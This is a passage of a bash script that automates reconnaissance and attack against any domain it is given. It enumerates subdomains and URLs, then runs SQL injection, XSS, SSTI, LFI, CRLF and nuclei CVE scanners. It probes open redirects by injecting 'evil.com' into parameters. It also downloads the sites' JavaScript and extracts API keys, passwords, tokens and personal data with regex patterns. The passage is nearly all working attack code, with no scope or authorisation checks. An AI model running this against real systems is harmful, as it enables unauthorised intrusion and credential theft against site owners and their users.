      | tee >(sed 's/\x1b\[[0-9;]*m//g' > output/$domain/httpx_pretty.txt)

    # 200s only, from the saved JSON (no second scan needed)
    jq -r 'select(.status_code==200) | .url' output/$domain/httpx_full.jsonl | anew output/$domain/subs_200.txt

    echo -e "$green [+]$CYAN Get All Urls (Waymore Deep Scan) "
    waymore -i $domain -mode U -oU output/$domain/raw_urls.txt \
      -l 0 \
      -lr 0 \
      -v

    echo -e "$green [+]$yellow Getting js/json/jsp "
    #cat output/$domain/subs.txt | httpx -silent | anew output/$domain/alive.txt
    cat output/$domain/raw_urls.txt | grep -i -E "\.js" | egrep -v "\.json|\.jsp" | anew output/$domain/js.txt


    echo $2
    echo -e "$CYAN${BOLD} [+] Parsing With $BLUE(Custom)$CYAN GF ${NC}" #GF is a grep wrapper using a set of paramiters to check for whats most likely to match the given exploit

# Authentication & Secrets (API keys, OAuth tokens, etc.)
#cat output/$domain/raw_urls.txt | gf api-keys | anew output/$domain/auth_and_keys.txt

# httpx -sc -td -title -probe -fhr -location -mc 200

# Vulnerabilities & Exploitable Patterns (RCE, SQLi, XSS, CSRF, IDOR)
cat output/$domain/raw_urls.txt | gf rce | anew output/$domain/rce_patterns.txt
cat output/$domain/raw_urls.txt | gf rce-2 | anew output/$domain/rce_patterns.txt
cat output/$domain/raw_urls.txt | gf ssti | anew output/$domain/ssti.txt
cat output/$domain/raw_urls.txt | gf sqli-error | anew output/$domain/sqli_patterns.txt
cat output/$domain/raw_urls.txt | gf sqli | anew output/$domain/sqli_patterns.txt
cat output/$domain/raw_urls.txt | gf xss | anew output/$domain/xss_patterns.txt
cat output/$domain/raw_urls.txt | gf domxss | anew output/$domain/xss_patterns.txt
cat output/$domain/raw_urls.txt | gf csrf | anew output/$domain/csrf.txt
cat output/$domain/raw_urls.txt | gf redirect | anew output/$domain/or.txt
cat output/$domain/raw_urls.txt | gf or | anew output/$domain/or.txt
cat output/$domain/raw_urls.txt | gf csrf-error | anew output/$domain/csrf.txt
cat output/$domain/raw_urls.txt | gf idor | anew output/$domain/authorization_patterns.txt
cat output/$domain/raw_urls.txt | gf ssrf | anew output/$domain/ssrf.txt
cat output/$domain/raw_urls.txt | gf lfi | anew output/$domain/lfi.txt

    echo -e "$yellow [+]$green Finding Hidden Files "
    cat output/$domain/raw_urls.txt | grep --color=auto -E "\.xls|\.xml|\.xlsx|\.pdf|\.sql|\.doc|\.docx|\.pptx|\.txt|\.zip|\.tar.gz|\.tgz|\.bak|\.7z|\.rar" | anew output/$domain/hidden_files.txt
    js_secrets

    echo -e "${BOLD} $BLUE [+]$green Done $BLUE [+] "

}
scan_file(){ # Loop through a list of domains from a file
    if [ ! -f "$domain" ]; then
        echo -e "$RED[-] File not found: $domain${NC}"
        exit 1
    fi

    echo -ne "${CYAN}[?] What do you want to name the output folder for the scan? ${NC}"
    read -r outname

    output_dir="output/$outname"
    mkdir -p "$output_dir"
    echo -e "$magenta Output will be stored in: $output_dir$NC\n"

    while IFS= read -r line || [[ -n "$line" ]]; do
        current_domain=$(echo "$line" | sed -E 's|https?://||g' | tr -d '[:space:]')
        echo -e "$BLUE[+] Processing: $current_domain${NC}"

        domain_dir="$output_dir/$current_domain"
        mkdir -p "$domain_dir"

        echo -e "$green [+]$RED Sub Finder "
        subfinder -d "$current_domain" -silent -all | anew "$domain_dir/subs.txt"

        echo -e "$green [+]$RED Checking Subs for 200 "
        cat "$domain_dir/subs.txt" | httpx -sc -td -title -probe -fhr -location  | anew "$domain_dir/subs_deep.txt"

        echo -e "$green [+]$CYAN Get All Urls "
        gau --subs "$current_domain" | anew "$domain_dir/raw_urls.txt"

        echo -e "$green [+]$yellow Getting js/json/jsp "
        cat "$domain_dir/raw_urls.txt" | grep -i -E "\.js" | egrep -v "\.json|\.jsp" | anew "$domain_dir/js.txt"

        echo -e "$BLUE[+] Done with $current_domain${NC}\n"

    done < "$domain"

    echo -e "$green[✔] Finished scanning all domains in '$domain'.$NC"
}


secrets() {
    echo -e "$CYAN${BOLD} \n [!] SecretFinder scan on JS files: \n${NC}"

    if [ ! -f output/$domain/js.txt ]; then
        echo -e "$RED [-] No js.txt found — run --scan/--cscan first.${NC}"
        return 1
    fi

    mkdir -p output/$domain/secrets

    echo -e "$green [+]$CYAN Running SecretFinder against each JS file ${NC}"
    while IFS= read -r js_url || [[ -n "$js_url" ]]; do
        [ -z "$js_url" ] && continue
        fname=$(echo "$js_url" | md5sum | cut -d' ' -f1)
        python3 ~/tools/SecretFinder/SecretFinder.py -i "$js_url" -o cli 2>/dev/null | anew output/$domain/secrets/"$fname".txt
    done < output/$domain/js.txt

    cat output/$domain/secrets/*.txt 2>/dev/null | anew output/$domain/secrets_all.txt
    found output/$domain/secrets_all.txt "possible secrets"
    echo -e "$CYAN${BOLD} [!]$green Dumping API Keys $CYAN[!] ${NC}"
    cat output/$domain/js.txt | mantra | anew output/$domain/api_keys.txt
}

scope_scan() { # Loop through a list of domains/URLs from a file, merging everything into ONE output folder
    if [ ! -f "$domain" ]; then
        echo -e "$RED[-] File not found: $domain${NC}"
        exit 1
    fi

    echo -ne "${CYAN}[?] What do you want to name this scope's output folder? ${NC}"
    read -r outname
    outname=$(echo "$outname" | tr -d '[:space:]')
    if [ -z "$outname" ]; then
        echo -e "$RED[-] Need a folder name.${NC}"
        return 1
    fi

    if [ -f output/$outname/raw_urls.txt ]; then
        echo -e "$yellow${BOLD} [!] output/$outname/raw_urls.txt already exists. Skipping re-scan, re-parsing with current GF patterns.${NC}"
        echo -e "$yellow     (Delete output/$outname to force a fresh scope scan.)${NC}"
        domain=$outname
        gfparse
        return 0
    fi

    mkdir -p output/$outname
    echo -e "$magenta Scope output will be merged into: output/$outname/${NC}\n"
    trap : SIGINT

    total=$(grep -c . "$domain")
    count=0
    while IFS= read -r line || [[ -n "$line" ]]; do
        target=$(echo "$line" | sed -E 's|https?://||g' | tr -d '[:space:]')
        [ -z "$target" ] && continue
        count=$((count+1))
        echo -e "$BLUE[+] ($count/$total) Processing: $target${NC}"

        echo -e "$green   [+]$RED Subfinder "
        subfinder -d "$target" -silent -all | anew output/$outname/subs.txt

        echo -e "$green   [+]$CYAN Waymore "
        waymore -i "$target" -mode U -oU output/$outname/raw_urls_tmp.txt
        cat output/$outname/raw_urls_tmp.txt 2>/dev/null | anew output/$outname/raw_urls.txt
        rm -f output/$outname/raw_urls_tmp.txt
    done < "$domain"

    echo -e "$green [+]$RED Checking merged subs for 200 "
    cat output/$outname/subs.txt | httpx -sc | grep "200" | awk '{print $1}' | anew output/$outname/subs_200.txt

    echo -e "$green [+]$yellow Pulling JS files from the merged URL list "
    cat output/$outname/raw_urls.txt | grep -i -E "\.js" | egrep -v "\.json|\.jsp" | anew output/$outname/js.txt

    domain=$outname
    gfparse

    echo -e "$green[✔] Scope scan complete. Everything merged into output/$outname/ (raw_urls.txt, subs.txt, js.txt, + all gf-pattern files).${NC}"
    echo -e "$yellow     You can now run --or/--xss/--sqli/--lfi/--nuke/--hailmary against it with: $0 <option> $outname${NC}"
}



nuke_cve() {
    echo -e "$CYAN${BOLD} \n [!] Nuclei CVE scan: \n${NC}"
    nuclei -l output/$domain/subs_200.txt -tags cve -s critical,high,medium,low | anew output/$domain/cve.txt
    found output/$domain/cve.txt "CVEs"
}

sqli_nuclei() {
    echo -e "$CYAN${BOLD} \n [!] SQL Injection scan: \n${NC}"
    if [ ! -s output/$domain/sqli.txt ]; then
        echo -e "$RED [-] No sqli.txt — run --scan/--cscan (or --gf) first.${NC}"
        return 1
    fi
    echo -e "$green [+]$CYAN Quick error-based probe ${NC}"
    cat output/$domain/sqli.txt | qsreplace "'" | httpx -silent -mr "SQL syntax|mysql_fetch|ORA-01756|PostgreSQL.*ERROR|SQLite/JDBCDriver|Warning.*\Wmysqli?_" | anew output/$domain/sqli_errors.txt

    echo -e "$green [+]$CYAN Nuclei SQLi templates ${NC}"
    cat output/$domain/sqli.txt | nuclei -tags sqli | anew output/$domain/sqli_vuln.txt

    #cat output/$domain/raw_urls.txt | grep -i 'ogin' | anew output/$domain/login_pages.txt

    found output/$domain/sqli_vuln.txt "SQLi"
}


sqli_inj_hbsli() { # ignore
    echo -e "$CYAN${BOLD} \n [!] Injection Database Params: \n${NC}"
    cat output/$domain/sqli.txt
    python3 /root/HBSLI/inject.py -l output/$domain/sqli.txt -p /root/HBSLI/payloads.txt -H /root/HBSLI/headers.txt | anew output/$domain/vVULN_sqli
    [ -s output/$domain/VULN_sqli.txt ] && echo -e "$green${BOLD} [+] FOUND VULN sqli [+] Check output/$domain/VULN_sqli.txt for output ${NC}" || echo -e "$RED [+] No sqli Found[+] ${NC}"
}
sqli_inj_scanqli() { ## can ignore 
    echo -e "$CYAN${BOLD} \n [!] Injection Database Params: \n${NC}"
    #cat output/$domain/sqli.txt
    #python3 /root/HBSLI/inject.py -l output/$domain/sqli.txt -p /root/HBSLI/payloads.txt -H /root/HBSLI/headers.txt | anew output/$domain/vVULN_sqli
    for url in $(cat output/$domain/sqli.txt); do python3 tools/ScanQLi/scanqli.py -u $url -o output/$domain/VULN_sqli; print $url; anew output/$domain/VULN_sqli; done
    [ -s output/$domain/VULN_sqli.txt ] && echo -e "$green${BOLD} [+] FOUND VULN sqli [+] Check output/$domain/VULN_sqli.txt for output ${NC}" || echo -e "$RED [+] No sqli Found[+] ${NC}"
}
sqli_sniper() {
    echo -e "$CYAN${BOLD} \n [!] Injection Database Params: \n${NC}"
    #cat output/$domain/sqli.txt
    python3 tools/SqliSniper/sqlisniper.py --payload tools/SqliSniper/payloads.txt --headers tools/SqliSniper/headers.txt -r output/$domain/sqli.txt | anew output/$domain/VULN_sqli
    [ -s output/$domain/VULN_sqli.txt ] && echo -e "$green${BOLD} [+] FOUND VULN sqli [+] Check output/$domain/VULN_sqli.txt for output ${NC}" || echo -e "$RED [+] No sqli Found[+] ${NC}"
    ##run sqlmap here? sure
    #
}


crlffuzz() {
    echo -e "$CYAN${BOLD} \n [!] CRLF scan: \n${NC}"
    if [ ! -s output/$domain/xss.txt ]; then
        echo -e "$RED [-] No xss.txt yet — run --xss first (crlf reuses that URL list).${NC}"
        return 1
    fi
    crlfuzz --list output/$domain/xss.txt --output output/$domain/crlf-results.txt
    found output/$domain/crlf-results.txt "CRLF"
}
csrf2() {
    echo -e "$CYAN${BOLD} \n [!] CSRF Scan: \n${NC}"
    cat output/$domain/subs_alive.txt | httpx -silent -mc 200 -include-response-header -tls-grab 2>/dev/null | httpx -silent -H "Cookie:" -vhost 2>/dev/null | anew output/$domain/csrf_vuln.txt
    cat output/$domain/subs_alive.txt | nuclei -tags csrf | anew output/$domain/csrf_vuln.txt
}
lfi() {
    echo -e "$CYAN${BOLD} \n [!] LFI Scan: \n$yellow" # check the LFIscanner dir for an output / should edit the LFIscanner.py and have it output the "VULN" to a file
    for url in $(cat output/$domain/lfi_qsr.txt); do python3 /root/tools/LFIscanner/LFIscanner.py -t $url -p /root/tools/LFIscanner/payloads.txt; print $url; anew output/$domain/VULN_lfi; done
}
lfi_nuclei() {
    echo -e "$CYAN${BOLD} \n [!] LFI scan: \n${NC}"
    if [ ! -s output/$domain/lfi.txt ]; then
        echo -e "$RED [-] No lfi.txt — run --scan/--cscan (or --gf) first.${NC}"
        return 1
    fi
    cat output/$domain/lfi.txt | nuclei -tags lfi | anew output/$domain/lfi_vuln.txt
    cat output/$domain/img_traversal.txt 2>/dev/null | nuclei -tags lfi,traversal | anew output/$domain/lfi_vuln.txt
    found output/$domain/lfi_vuln.txt "LFI"
}

xss() {
    echo -e "$green${BOLD} \n [!] XSS Scan: \n${NC}"
    cat output/$domain/gxss_dump.txt | dalfox pipe | anew output/$domain/VULN_xss.txt
    [ -s output/$domain/VULN_xss.txt ] && echo -e "$yellow${BOLD} [+] FOUND VULN XSS [+] Check output/$domain/VULN_xss.txt for output ${NC}" || echo  -e "$RED [+] No XSS Found[+] ${NC}"
}
ssti() {
    echo -e "$yellow${BOLD} \n [!] SSTI Scan: \n$CYAN"
    for url in $(cat output/$domain/gxss_dump.txt); do python3.9 tools/tplmap/tplmap.py -u $url; anew output/$domain/VULN_ssti; done
    [ -s output/$domain/VULN_ssti.txt ] && echo -e "$green${BOLD} [+] FOUND VULN SSTI [+] Check output/$domain/VULN_ssti.txt for output ${NC}" || echo -e "$RED [+] No SSTI Found[+] ${NC}"

}
or_nuclei() {
    echo -e "$CYAN${BOLD} \n [!] Open Redirect Scan: \n${NC}"
    cat output/$domain/or.txt | uro | qsreplace "https://evil.com" | httpx -silent -fr -mr "https://evil.com" | anew output/$domain/VULN_or.txt
    cat output/ | nuclei -tags redirect | anew output/$domain/vuln_nuclei_or.txt
    found output/$domain/VULN_or.txt "Open Redirect"
}
or_oldfasioned() {
    echo -e "$CYAN${BOLD} \n [!] Open Redirect: \n${NC}"
    cat output/$domain/or.txt| grep "=" | dedupe | qsreplace 'http://example.com' | httpx -fr -title -match-string 'Example Domain' | anew output/$domain/VULN_or.txt
    cat output/$domain/or,txt | grep -a -i \=http | qsreplace 'http://evil.com' | while read host; do curl -s -L "$host" -I | grep "http://evil.com" && echo -e "$host \033[0;31mVulnerable\n"; done
}
keys(){
        echo -e "$CYAN${BOLD} [!]$green Dumping API Keys $CYAN[!] ${NC}"
        cat output/$domain/js.txt | mantra | anew output/$domain/api_keys.txt
}
js_secrets() {
    echo -e "$CYAN${BOLD} \n [!] JS Secret Pattern Scan: \n${NC}"

    mkdir -p output/$domain/js_files
    output_file="output/$domain/js_secrets.txt"
    : > "$output_file"   # truncate/create fresh each run

    declare -A patterns
    patterns=(
        ["API Key"]='[A-Za-z0-9]{32}'
        ["Credentials"]='(password|passwd|pwd|user|key|username|usr|email|e-mail|mail)[[:space:]]*=[[:space:]]*["\047]?([A-Za-z0-9@#$%^&*()_+:\-]+)'
        ["Personal Data"]='(name|email|phone)[[:space:]]*=[[:space:]]*["\047]?([^"\047 >]+)'
        ["Token"]='[A-Za-z0-9_\-]{64}'
        ["URL"]='http[s]?://[A-Za-z0-9.-]+/?[A-Za-z0-9/_?&=-]*'
        ["Custom Pattern"]='(access_key|access_token|admin_pass|admin_user|algolia_admin_key|algolia_api_key|alias_pass|alicloud_access_key|amazon_secret_access_key|amazonaws|ansible_vault_password|aos_key|api_key|api_key_secret|api_key_sid|api_secret|api\.googlemaps AIza|apidocs|apikey|apiSecret|app_debug|app_id|app_key|app_log_level|app_secret|appkey|appkeysecret|application_key|appsecret|appspot|auth_token|authorizationToken|authsecret|aws_access|aws_access_key_id|aws_bucket|aws_key|aws_secret|aws_secret_key|aws_token|AWSSecretKey|b2_app_key|bashrc password|bintray_apikey|bintray_gpg_password|bintray_key|bintraykey|bluemix_api_key|bluemix_pass|browserstack_access_key|bucket_password|bucketeer_aws_access_key_id|bucketeer_aws_secret_access_key|built_branch_deploy_key|bx_password|cache_driver|cache_s3_secret_key|cattle_access_key|cattle_secret_key|certificate_password|ci_deploy_password|client_secret|client_zpk_secret_key|clojars_password|cloud_api_key|cloud_watch_aws_access_key|cloudant_password|cloudflare_api_key|cloudflare_auth_key|cloudinary_api_secret|cloudinary_name|codecov_token|config|conn\.login|connectionstring|consumer_key|consumer_secret|credentials|cypress_record_key|database_password|database_schema_test|datadog_api_key|datadog_app_key|db_password|db_server|db_username|dbpasswd|dbpassword|dbuser|deploy_password|digitalocean_ssh_key_body|digitalocean_ssh_key_ids|docker_hub_password|docker_key|docker_pass|docker_passwd|docker_password|dockerhub_password|dockerhubpassword|dot-files|dotfiles|droplet_travis_password|dynamoaccesskeyid|dynamosecretaccesskey|elastica_host|elastica_port|elasticsearch_password|encryption_key|encryption_password|env\.heroku_api_key|env\.sonatype_password|eureka\.awssecretkey)[a-z0-9_ .,\-]{0,25}(=|>|:=|\|\|:|<=|=>|:).{0,5}["\047]([0-9a-zA-Z\-_+=]{8,64})["\047]'
    )

    if [ ! -s output/$domain/js.txt ]; then
        echo -e "$yellow [+]$green Pulling .js URLs from raw_urls.txt ${NC}"
        cat output/$domain/raw_urls.txt | grep -i -E "\.js" | egrep -v "\.json|\.jsp" | anew output/$domain/js.txt
    fi

    if [ ! -s output/$domain/js.txt ]; then
        echo -e "$RED [-] No JS URLs found in output/$domain/js.txt — run --scan/--cscan first.${NC}"
        return 1
    fi

    echo -e "$green [+]$CYAN Downloading JS files ${NC}"
    while IFS= read -r url || [[ -n "$url" ]]; do
        [ -z "$url" ] && continue
        fname=$(echo "$url" | md5sum | cut -d' ' -f1)
        filename="output/$domain/js_files/${fname}.js"
        [ -f "$filename" ] && continue
        curl -s "$url" -o "$filename"
    done < output/$domain/js.txt

    echo -e "$green [+]$CYAN Scanning JS files for secrets ${NC}"
    for file in output/$domain/js_files/*.js; do
        [ -e "$file" ] || continue
        for label in "${!patterns[@]}"; do
            if grep -P -i "${patterns[$label]}" "$file" >/dev/null 2>&1; then
                echo "[$label] found in $file:" >> "$output_file"
                grep -Po -i "${patterns[$label]}" "$file" >> "$output_file"
                echo "" >> "$output_file"
            fi
        done
    done

    found "$output_file" "JS secrets"
}
domain=""
actions=()
all_actions=(
    --scan-deep
    --sqli2
    --sqli3
    --nuke-sqli
    --or
    --or-quick
    --xss
    --ssti
    --lfi
    --lfi-nuclei
    --csrf
    --crlf
    --js-secrets
    --keys
    --nuke-cve
    --dalfox
)

for arg in "$@"; do
    if [[ $arg == "--all" ]]; then
        actions+=("${all_actions[@]}")
    elif [[ $arg == --* ]]; then
        actions+=("$arg")
    else
        if [ -z "$domain" ]; then
            domain="$arg"
        fi
    fi
done

if [ "${#actions[@]}" -eq 0 ]; then
    help
fi

run_action() {
    case "$1" in
        --help)        help ;;
        --scan)        vuln1 ;;
        --scan-deep)   dcan ;;
        --scan-file)   scan_file ;;
        --scope-scan)  scope_scan ;;
        --exploit)     vuln2 ;;
        --lscan)       lscan ;;
        --odd-scan)    of ;;
        --js)          js_secrets ;;
        --ts)          touchy_scan ;;
        --sqli2)       sqli_inj_scanqli ;;
        --sqli3)       sqli_sniper ;;
        --nuke-sqli)   sqli_nuclei ;;
        --or)          or_nuclei ;;
        --or-quick)    or_oldfasioned ;;
        --xss)         xss ;;
        --ssti)        ssti ;;
        --lfi)         lfi ;;
        --lfi-nuclei)  lfi_nuclei ;;
        --csrf)        csrf2 ;;
        --crlf)        crlffuzz ;;
        --js-secret)   secrets ;;
        --keys)        keys ;;
        --nuke-cve)    nuke_cve ;;
        --dalfox|--df-exploit) dalfox ;;
        *)
            echo -e "${RED}Unknown option: $1${NC}"
            ;;
    esac
}

for action in "${actions[@]}"; do
    run_action "$action"
done

